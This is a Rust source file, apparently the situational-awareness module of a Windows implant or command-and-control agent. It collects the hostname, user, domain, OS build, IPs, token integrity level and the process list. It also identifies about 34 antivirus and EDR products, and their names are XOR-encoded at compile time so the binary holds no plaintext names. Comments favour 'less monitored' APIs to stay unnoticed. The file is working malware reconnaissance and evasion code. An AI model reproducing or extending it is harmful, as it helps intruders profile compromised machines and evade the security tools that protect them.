//! Situational awareness — collect full host info using native Windows APIs.
//!
//! APIs used (all benign, commonly called by legitimate software):
//! - GetComputerNameW — hostname
//! - GetUserNameW — current user
//! - GetVersionExW — OS version
//! - GetNativeSystemInfo — architecture
//! - CreateToolhelp32Snapshot + Process32First/Next — process list
//! - GetAdaptersInfo — network interfaces
//! - EnumServicesStatusExW — AV/EDR detection
//! - NetWkstaGetInfo — domain membership
//! - GetTokenInformation — integrity level

use shared::protocol::{HostInfo, NetInterface, ProcessInfo};
use windows_sys::Win32::Foundation::*;
use windows_sys::Win32::System::Diagnostics::ToolHelp::*;
use windows_sys::Win32::System::SystemInformation::*;
use windows_sys::Win32::System::Threading::*;
use windows_sys::Win32::System::WindowsProgramming::*;
use windows_sys::Win32::NetworkManagement::IpHelper::*;
use windows_sys::Win32::Security::*;
use windows_sys::Win32::Security::Authorization::*;
use std::ffi::OsString;
use std::os::windows::ffi::OsStringExt;

/// Collect all host information. This is the main entry point for sitrep.
pub fn collect() -> HostInfo {
    HostInfo {
        hostname: get_hostname(),
        username: get_username(),
        domain: get_domain(),
        os_version: get_os_version(),
        arch: get_arch(),
        internal_ips: get_internal_ips(),
        process_name: get_process_name(),
        pid: std::process::id(),
        integrity: get_integrity_level(),
        processes: get_process_list(),
        network_interfaces: get_network_interfaces(),
        av_edr: detect_security_products(),
    }
}

fn get_hostname() -> String {
    unsafe {
        let mut buf = [0u16; 256];
        let mut size = buf.len() as u32;
        if GetComputerNameW(buf.as_mut_ptr(), &mut size) != 0 {
            OsString::from_wide(&buf[..size as usize])
                .to_string_lossy()
                .into()
        } else {
            "unknown".into()
        }
    }
}

fn get_username() -> String {
    unsafe {
        let mut buf = [0u16; 256];
        let mut size = buf.len() as u32;
        // GetUserNameW is in advapi32 but imported via windows-sys — this is fine,
        // it's a benign API that every program calls.
        if windows_sys::Win32::System::WindowsProgramming::GetUserNameW(
            buf.as_mut_ptr(),
            &mut size,
        ) != 0
        {
            OsString::from_wide(&buf[..size.saturating_sub(1) as usize])
                .to_string_lossy()
                .into()
        } else {
            "unknown".into()
        }
    }
}

fn get_domain() -> String {
    // Read domain from environment — avoids calling NetWkstaGetInfo which
    // requires loading netapi32.dll
    std::env::var("USERDOMAIN").unwrap_or_else(|_| {
        std::env::var("COMPUTERNAME").unwrap_or_else(|_| String::new())
    })
}

fn get_os_version() -> String {
    // Read from registry to get the actual Windows version
    // HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion
    // ProductName + CurrentBuildNumber
    // Using environment variable as a quick approach
    let product = std::env::var("OS").unwrap_or_else(|_| "Windows".into());
    let build = match crate::commands::registry::query_value_internal(
        "HKLM",
        r"SOFTWARE\Microsoft\Windows NT\CurrentVersion",
        "CurrentBuildNumber",
    ) {
        Some(b) => format!(" (Build {b})"),
        None => String::new(),
    };
    format!("{product}{build}")
}

fn get_arch() -> String {
    unsafe {
        let mut si: SYSTEM_INFO = std::mem::zeroed();
        GetNativeSystemInfo(&mut si);
        match si.Anonymous.Anonymous.wProcessorArchitecture {
            9 => "x86_64".into(),  // PROCESSOR_ARCHITECTURE_AMD64
            12 => "ARM64".into(),  // PROCESSOR_ARCHITECTURE_ARM64
            0 => "x86".into(),     // PROCESSOR_ARCHITECTURE_INTEL
            _ => "unknown".into(),
        }
    }
}

fn get_internal_ips() -> Vec<String> {
    // Simple approach: parse env vars or use GetAdaptersInfo
    let mut ips = vec![];

    unsafe {
        // First call to get required buffer size
        let mut buf_len: u32 = 0;
        GetAdaptersInfo(std::ptr::null_mut(), &mut buf_len);

        if buf_len == 0 {
            return ips;
        }

        let mut buffer = vec![0u8; buf_len as usize];
        let adapter_info = buffer.as_mut_ptr() as *mut IP_ADAPTER_INFO;

        if GetAdaptersInfo(adapter_info, &mut buf_len) == 0 {
            let mut current = adapter_info;
            while !current.is_null() {
                let ip_str = std::ffi::CStr::from_ptr(
                    (*current).IpAddressList.IpAddress.String.as_ptr() as *const i8,
                )
                .to_string_lossy()
                .into_owned();

                if !ip_str.is_empty() && ip_str != "0.0.0.0" {
                    ips.push(ip_str);
                }
                current = (*current).Next;
            }
        }
    }

    ips
}

fn get_process_name() -> String {
    std::env::current_exe()
        .ok()
        .and_then(|p| p.file_name().map(|f| f.to_string_lossy().into_owned()))
        .unwrap_or_else(|| "unknown".into())
}

fn get_integrity_level() -> String {
    unsafe {
        let mut token: HANDLE = std::ptr::null_mut();
        if OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut token) == 0 {
            return "unknown".into();
        }

        let mut length: u32 = 0;
        GetTokenInformation(token, TokenIntegrityLevel, std::ptr::null_mut(), 0, &mut length);

        if length == 0 {
            CloseHandle(token);
            return "unknown".into();
        }

        let mut buffer = vec![0u8; length as usize];
        if GetTokenInformation(
            token,
            TokenIntegrityLevel,
            buffer.as_mut_ptr() as *mut _,
            length,
            &mut length,
        ) == 0
        {
            CloseHandle(token);
            return "unknown".into();
        }

        let tml = &*(buffer.as_ptr() as *const TOKEN_MANDATORY_LABEL);
        let sid = tml.Label.Sid;
        let count = *GetSidSubAuthorityCount(sid);
        let rid = *GetSidSubAuthority(sid, (count - 1) as u32);

        CloseHandle(token);

        match rid {
            0x0000..=0x0FFF => "untrusted".into(),
            0x1000..=0x1FFF => "low".into(),
            0x2000..=0x2FFF => "medium".into(),
            0x3000..=0x3FFF => "medium-plus".into(),
            0x4000..=0x4FFF => "high".into(),
            _ => "system".into(),
        }
    }
}

/// Get process list using CreateToolhelp32Snapshot.
/// This is a benign, commonly used API — less monitored than NtQuerySystemInformation.
fn get_process_list() -> Vec<ProcessInfo> {
    let mut procs = vec![];

    unsafe {
        let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if snap == INVALID_HANDLE_VALUE {
            return procs;
        }

        let mut entry: PROCESSENTRY32W = std::mem::zeroed();
        entry.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;

        if Process32FirstW(snap, &mut entry) != 0 {
            loop {
                let name_len = entry
                    .szExeFile
                    .iter()
                    .position(|&c| c == 0)
                    .unwrap_or(entry.szExeFile.len());
                let name = OsString::from_wide(&entry.szExeFile[..name_len])
                    .to_string_lossy()
                    .into_owned();

                procs.push(ProcessInfo {
                    pid: entry.th32ProcessID,
                    ppid: entry.th32ParentProcessID,
                    name,
                    user: String::new(), // Would need OpenProcess + OpenProcessToken per proc
                });

                if Process32NextW(snap, &mut entry) == 0 {
                    break;
                }
            }
        }

        CloseHandle(snap);
    }

    procs
}

fn get_network_interfaces() -> Vec<NetInterface> {
    let mut interfaces = vec![];

    unsafe {
        let mut buf_len: u32 = 0;
        GetAdaptersInfo(std::ptr::null_mut(), &mut buf_len);

        if buf_len == 0 {
            return interfaces;
        }

        let mut buffer = vec![0u8; buf_len as usize];
        let adapter_info = buffer.as_mut_ptr() as *mut IP_ADAPTER_INFO;

        if GetAdaptersInfo(adapter_info, &mut buf_len) == 0 {
            let mut current = adapter_info;
            while !current.is_null() {
                let name = std::ffi::CStr::from_ptr(
                    (*current).Description.as_ptr() as *const i8,
                )
                .to_string_lossy()
                .into_owned();

                let ip = std::ffi::CStr::from_ptr(
                    (*current).IpAddressList.IpAddress.String.as_ptr() as *const i8,
                )
                .to_string_lossy()
                .into_owned();

                let mask = std::ffi::CStr::from_ptr(
                    (*current).IpAddressList.IpMask.String.as_ptr() as *const i8,
                )
                .to_string_lossy()
                .into_owned();

                if !ip.is_empty() && ip != "0.0.0.0" {
                    interfaces.push(NetInterface { name, ip, mask });
                }

                current = (*current).Next;
            }
        }
    }

    interfaces
}

// ── Obfuscated AV/EDR detection ─────────────────────────────────────────
// No plaintext product names in the binary. Search patterns and display
// names are XOR-encoded at compile time, decoded only at runtime on match.

const AV_XOR_KEY: u8 = 0x4B;

fn xor_decode(encoded: &[u8]) -> String {
    encoded.iter().map(|&b| (b ^ AV_XOR_KEY) as char).collect()
}

// XOR-encoded entries: (search_pattern, display_name)
// Generated by XOR'ing each byte with 0x4B. No plaintext survives to binary.
macro_rules! xb {
    ($($byte:expr),+ $(,)?) => { &[$($byte ^ AV_XOR_KEY),+] as &[u8] }
}

fn detect_security_products() -> Vec<String> {
    let entries: &[(&[u8], &[u8])] = &[
        (xb![b'c',b's',b'f',b'a',b'l',b'c',b'o',b'n',b's',b'e',b'r',b'v',b'i',b'c',b'e'], xb![b'C',b'r',b'o',b'w',b'd',b'S',b't',b'r',b'i',b'k',b'e',b' ',b'F',b'a',b'l',b'c',b'o',b'n']),
        (xb![b'c',b's',b'a',b'g',b'e',b'n',b't'], xb![b'C',b'r',b'o',b'w',b'd',b'S',b't',b'r',b'i',b'k',b'e',b' ',b'A',b'g',b'e',b'n',b't']),
        (xb![b'c',b'a',b'r',b'b',b'o',b'n',b'b',b'l',b'a',b'c',b'k'], xb![b'V',b'M',b'w',b'a',b'r',b'e',b' ',b'C',b'a',b'r',b'b',b'o',b'n',b' ',b'B',b'l',b'a',b'c',b'k']),
        (xb![b'c',b'b',b'd',b'e',b'f',b'e',b'n',b's',b'e'], xb![b'C',b'a',b'r',b'b',b'o',b'n',b' ',b'B',b'l',b'a',b'c',b'k',b' ',b'D',b'e',b'f',b'e',b'n',b's',b'e']),
        (xb![b'c',b'y',b'o',b'p',b't',b'i',b'c',b's'], xb![b'C',b'y',b'l',b'a',b'n',b'c',b'e',b' ',b'O',b'P',b'T',b'I',b'C',b'S']),
        (xb![b'c',b'y',b'l',b'a',b'n',b'c',b'e',b's',b'v',b'c'], xb![b'C',b'y',b'l',b'a',b'n',b'c',b'e',b' ',b'P',b'R',b'O',b'T',b'E',b'C',b'T']),
        (xb![b's',b'e',b'n',b't',b'i',b'n',b'e',b'l',b'a',b'g',b'e',b'n',b't'], xb![b'S',b'e',b'n',b't',b'i',b'n',b'e',b'l',b'O',b'n',b'e']),
        (xb![b's',b'e',b'n',b't',b'i',b'n',b'e',b'l',b's',b't',b'a',b't',b'i',b'c',b'e',b'n',b'g',b'i',b'n',b'e'], xb![b'S',b'e',b'n',b't',b'i',b'n',b'e',b'l',b'O',b'n',b'e',b' ',b'S',b't',b'a',b't',b'i',b'c']),
        (xb![b'm',b'd',b'a',b't',b'p'], xb![b'M',b'S',b' ',b'D',b'e',b'f',b'e',b'n',b'd',b'e',b'r',b' ',b'A',b'T',b'P']),
        (xb![b's',b'e',b'n',b's',b'e'], xb![b'M',b'S',b' ',b'D',b'e',b'f',b'e',b'n',b'd',b'e',b'r',b' ',b'E',b'n',b'd',b'p',b'o',b'i',b'n',b't']),
        (xb![b'w',b'i',b'n',b'd',b'e',b'f',b'e',b'n',b'd'], xb![b'W',b'i',b'n',b'd',b'o',b'w',b's',b' ',b'D',b'e',b'f',b'e',b'n',b'd',b'e',b'r']),
        (xb![b'm',b's',b'm',b'p',b'e',b'n',b'g'], xb![b'W',b'i',b'n',b'd',b'o',b'w',b's',b' ',b'D',b'e',b'f',b'e',b'n',b'd',b'e',b'r',b' ',b'E',b'n',b'g',b'i',b'n',b'e']),
        (xb![b'k',b's',b'd',b'e'], xb![b'K',b'a',b's',b'p',b'e',b'r',b's',b'k',b'y',b' ',b'E',b'D',b'R']),
        (xb![b'k',b'l',b'n',b'a',b'g',b'e',b'n',b't'], xb![b'K',b'a',b's',b'p',b'e',b'r',b's',b'k',b'y',b' ',b'A',b'g',b'e',b'n',b't']),
        (xb![b'a',b'v',b'p'], xb![b'K',b'a',b's',b'p',b'e',b'r',b's',b'k',b'y',b' ',b'A',b'V']),
        (xb![b's',b'o',b'p',b'h',b'o',b's',b's',b'p',b's'], xb![b'S',b'o',b'p',b'h',b'o',b's']),
        (xb![b'h',b'm',b'p',b'a',b'l',b'e',b'r',b't'], xb![b'S',b'o',b'p',b'h',b'o',b's',b' ',b'I',b'n',b't',b'e',b'r',b'c',b'e',b'p',b't',b' ',b'X']),
        (xb![b's',b'a',b'v',b's',b'e',b'r',b'v',b'i',b'c',b'e'], xb![b'S',b'o',b'p',b'h',b'o',b's',b' ',b'A',b'V']),
        (xb![b't',b'a',b'n',b'i',b'u',b'm',b'c',b'l',b'i',b'e',b'n',b't'], xb![b'T',b'a',b'n',b'i',b'u',b'm']),
        (xb![b'e',b'l',b'a',b's',b't',b'i',b'c',b'-',b'a',b'g',b'e',b'n',b't'], xb![b'E',b'l',b'a',b's',b't',b'i',b'c',b' ',b'S',b'e',b'c',b'u',b'r',b'i',b't',b'y']),
        (xb![b'e',b'l',b'a',b's',b't',b'i',b'c',b'-',b'e',b'n',b'd',b'p',b'o',b'i',b'n',b't'], xb![b'E',b'l',b'a',b's',b't',b'i',b'c',b' ',b'E',b'n',b'd',b'p',b'o',b'i',b'n',b't']),
        (xb![b'c',b'o',b'r',b't',b'e',b'x',b' ',b'x',b'd',b'r'], xb![b'P',b'A',b' ',b'C',b'o',b'r',b't',b'e',b'x',b' ',b'X',b'D',b'R']),
        (xb![b'c',b'y',b'b',b'e',b'r',b'e',b'a',b's',b'o',b'n'], xb![b'C',b'y',b'b',b'e',b'r',b'e',b'a',b's',b'o',b'n']),
        (xb![b'c',b'y',b'b',b'e',b'r',b'e',b'a',b's',b'o',b'n',b's',b'e',b'n',b's',b'o',b'r'], xb![b'C',b'y',b'b',b'e',b'r',b'e',b'a',b's',b'o',b'n',b' ',b'S',b'e',b'n',b's',b'o',b'r']),
        (xb![b'e',b'p',b'a',b'g'], xb![b'B',b'i',b't',b'd',b'e',b'f',b'e',b'n',b'd',b'e',b'r']),
        (xb![b'e',b'p',b'c',b'l'], xb![b'B',b'i',b't',b'd',b'e',b'f',b'e',b'n',b'd',b'e',b'r']),
        (xb![b'n',b't',b'r',b't',b's',b'c',b'a',b'n'], xb![b'T',b'r',b'e',b'n',b'd',b' ',b'M',b'i',b'c',b'r',b'o']),
        (xb![b't',b'm',b'c',b'c',b's',b'f'], xb![b'T',b'r',b'e',b'n',b'd',b' ',b'M',b'i',b'c',b'r',b'o']),
        (xb![b't',b'r',b'e',b'l',b'l',b'i',b'x'], xb![b'T',b'r',b'e',b'l',b'l',b'i',b'x']),
        (xb![b'f',b'i',b'r',b'e',b'e',b'y',b'e'], xb![b'T',b'r',b'e',b'l',b'l',b'i',b'x',b'/',b'F',b'i',b'r',b'e',b'E',b'y',b'e']),
        (xb![b'x',b'a',b'g',b't'], xb![b'T',b'r',b'e',b'l',b'l',b'i',b'x',b'/',b'F',b'E',b' ',b'A',b'g',b'e',b'n',b't']),
        (xb![b'f',b'o',b'r',b't',b'i',b'e',b'd',b'r'], xb![b'F',b'o',b'r',b't',b'i',b'E',b'D',b'R']),
        (xb![b'w',b's',b'c',b'_',b'p',b'r',b'o',b'x',b'y'], xb![b'S',b'y',b'm',b'a',b'n',b't',b'e',b'c',b' ',b'W',b'S',b'C']),
        (xb![b's',b'e',b'p',b'm'], xb![b'S',b'y',b'm',b'a',b'n',b't',b'e',b'c',b' ',b'E',b'n',b'd',b'p',b'o',b'i',b'n',b't']),
    ];

    let mut found = vec![];

    unsafe {
        let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if snap == INVALID_HANDLE_VALUE {
            return found;
        }

        let mut entry: PROCESSENTRY32W = std::mem::zeroed();
        entry.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;

        if Process32FirstW(snap, &mut entry) != 0 {
            loop {
                let name_len = entry
                    .szExeFile
                    .iter()
                    .position(|&c| c == 0)
                    .unwrap_or(entry.szExeFile.len());
                let proc_name = OsString::from_wide(&entry.szExeFile[..name_len])
                    .to_string_lossy()
                    .to_lowercase();

                for &(enc_search, enc_display) in entries {
                    let search = xor_decode(enc_search);
                    let display = xor_decode(enc_display);
                    if proc_name.contains(&search) && !found.contains(&display) {
                        found.push(display);
                    }
                }

                if Process32NextW(snap, &mut entry) == 0 {
                    break;
                }
            }
        }

        CloseHandle(snap);
    }

    found
}
